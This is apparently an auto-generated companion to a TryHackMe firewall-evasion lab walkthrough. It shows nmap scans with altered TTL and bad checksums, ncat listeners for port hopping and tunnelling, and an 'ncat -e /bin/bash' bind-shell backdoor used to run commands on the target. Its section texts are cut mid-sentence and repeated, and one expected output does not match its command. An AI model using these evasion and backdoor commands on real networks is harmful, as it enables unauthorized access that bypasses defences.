# Firewalls

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-080F907653616273`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: Firewalls.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Firewalls.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

A firewall is software or hardware that monitors the network traffic and compares it against a set of rules before passing or blocking it. One simple analogy is a guard or gatekeeper at the entrance of an event. This gatekeeper can check the ID of individuals against a set of rules before letting them enter (or leave). Before we go into more details about firewalls, it is helpful to remember the contents of an IP packet and TCP segment. The following figure shows the fields we expect to find in an IP header. If the figure below looks complicated, you don’t need to worry as we are only interested in a few fields. Different types of firewalls are capable of inspecting various packet fields; ho

## Concept

A firewall is software or hardware that monitors the network traffic and compares it against a set of rules before passing or blocking it. One simple analogy is a guard or gatekeeper at the entrance of an event. This gatekeeper can check the ID of individuals against a set of rules before letting them enter (or leave). Before we go into more details about firewalls, it is helpful to remember the contents of an IP packet and TCP segment. The following figure shows the fields we expect to find in an IP header. If the figure below looks complicated, you don’t need to worry as we are only interested in a few fields. Different types of firewalls are capable of inspecting various packet fields; ho

## Objective

Reproduce the documented solution for Firewalls and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Evasion via Modifying Header Fields
- Evasion via Modifying Header Fields (command 2)
- Evasion Using Port Hopping
- Evasion Using Port Hopping (command 2)

## Tools

nmap, netcat, socat, wireshark

## Phases

### analysis: Evasion via Modifying Header Fields

Nmap allows you to control various header fields that might help evade the firewall. You can: Set IP time-to-live Send packets with specified IP options Send packets with a wrong TCP/UDP checksum Set TTL Nmap gives you further control over the different fields in the IP header. One of the fields you can control is the Time-to-Live (TTL). Nmap options include --ttl VALUE to set the TTL to a custom value. This option might be useful if you think the default TTL exposes your port scan activities. I

Documented artifact:
Pentester Terminal

           
pentester@TryHackMe# nmap -sS -Pn --badsum -F {target_ip}
Host discovery disabled (-Pn). All addresses will be marked 'up' and scan times will be slower.
Starting Nmap 7.91 ( https://nmap.org ) at 2022-01-28 16:07 EET
Nmap scan report for {target_ip}
Host is up.
All 100 scanned ports on MACHINE_IP are filtered

Nmap done: 1 IP address (1 host up) scanned in 21.31 seconds

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sS -Pn --ttl 2 -F {target_ip}
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-10 22:21 EDT
Nmap scan report for {target_ip}
Host is up (0.20s latency).
Not shown: 97 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3389/tcp open  ms-wbt-server

Nmap done: 1 IP address (1 host up) scanned in 5.06 seconds

### analysis: Evasion via Modifying Header Fields (command 2)

Nmap allows you to control various header fields that might help evade the firewall. You can: Set IP time-to-live Send packets with specified IP options Send packets with a wrong TCP/UDP checksum Set TTL Nmap gives you further control over the different fields in the IP header. One of the fields you can control is the Time-to-Live (TTL). Nmap options include --ttl VALUE to set the TTL to a custom value. This option might be useful if you think the default TTL exposes your port scan activities. I

Documented artifact:
┌──(kali㉿kali)-[~]
└─$ sudo nmap -sS -Pn --badsum -F {target_ip}
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-10 22:24 EDT
Nmap scan report for {target_ip}
Host is up.
All 100 scanned ports on {target_ip} are in ignored states.
Not shown: 100 filtered tcp ports (no-response)

Nmap done: 1 IP address (1 host up) scanned in 21.31 seconds

**Expected:** ┌──(kali㉿kali)-[~]
└─$ sudo nmap -sS -Pn --ttl 2 -F {target_ip}
Starting Nmap 7.92 ( https://nmap.org ) at 2022-09-10 22:21 EDT
Nmap scan report for {target_ip}
Host is up (0.20s latency).
Not shown: 97 filtered tcp ports (no-response)
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
3389/tcp open  ms-wbt-server

Nmap done: 1 IP address (1 host up) scanned in 5.06 seconds

### analysis: Evasion Using Port Hopping

Three common firewall evasion techniques are: Port hopping Port tunneling Use of non-standard ports Port hopping is a technique where an application hops from one port to another till it can establish and maintain a connection. In other words, the application might try different ports till it can successfully establish a connection. Some “legitimate” applications use this technique to evade firewalls. In the following figure, the client kept trying different ports to reach the server till it dis

Documented artifact:
Pentester Terminal

           
pentester@TryHackMe$ ncat -lvnp 1025
Ncat: Version 7.91 ( https://nmap.org/ncat )
Ncat: Listening on :::1025
Ncat: Listening on 0.0.0.0:1025

**Expected:** shown in the terminal output below.

### analysis: Evasion Using Port Hopping (command 2)

Three common firewall evasion techniques are: Port hopping Port tunneling Use of non-standard ports Port hopping is a technique where an application hops from one port to another till it can establish and maintain a connection. In other words, the application might try different ports till it can successfully establish a connection. Some “legitimate” applications use this technique to evade firewalls. In the following figure, the client kept trying different ports to reach the server till it dis

Documented artifact:
Pentester Terminal

           
pentester@TryHackMe$ ncat -lvnp 1025
Ncat: Version 7.91 ( https://nmap.org/ncat )
Ncat: Listening on :::1025
Ncat: Listening on 0.0.0.0:1025
Ncat: Connection from {target_ip}.
Ncat: Connection from {target_ip}:51292.

**Expected:** shown in the terminal output below.

### analysis: Evasion Using Port Hopping (command 3)

Three common firewall evasion techniques are: Port hopping Port tunneling Use of non-standard ports Port hopping is a technique where an application hops from one port to another till it can establish and maintain a connection. In other words, the application might try different ports till it can successfully establish a connection. Some “legitimate” applications use this technique to evade firewalls. In the following figure, the client kept trying different ports to reach the server till it dis

Documented artifact:
┌──(kali㉿kali)-[~]
└─$ nc -nvlp 21
listening on [any] 21 ...
connect to [{target_ip}] from (UNKNOWN) [{target_ip}] 53434

**Expected:** shown in the terminal output below.

### analysis: Evasion Using Port Tunneling

Port tunneling is also known as port forwarding and port mapping. In simple terms, this technique forwards the packets sent to one destination port to another destination port. For instance, packets sent to port 80 on one system are forwarded to port 8080 on another system. Port Tunneling Using ncat Consider the case where you have a server behind the firewall that you cannot access from the outside. However, you discovered that the firewall does not block specific port(s). You can use this know

Documented artifact:
root@ip-10-10-15-106:~# nc {target_ip} 8008
GET /

Welcome to Our Local Server

        <REDACTED_FLAG>

### analysis: Evasion Using Non-Standard Ports

ncat -lvnp PORT_NUMBER -e /bin/bash will create a backdoor via the specified port number that lets you interact with the Bash shell. e or --exec executes the given command /bin/bash location of the command we want to execute On the AttackBox, we can run ncat {target_ip} PORT_NUMBER to connect to the target machine and interact with its shell. Considering the case that we have a firewall, it is not enough to use ncat to create a backdoor unless we can connect to the listening port number. Moreov

**Expected:** root@ip-10-10-237-131:~# ncat {target_ip} 8081
whoami
thmredteam

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `Firewalls.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/Firewalls.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
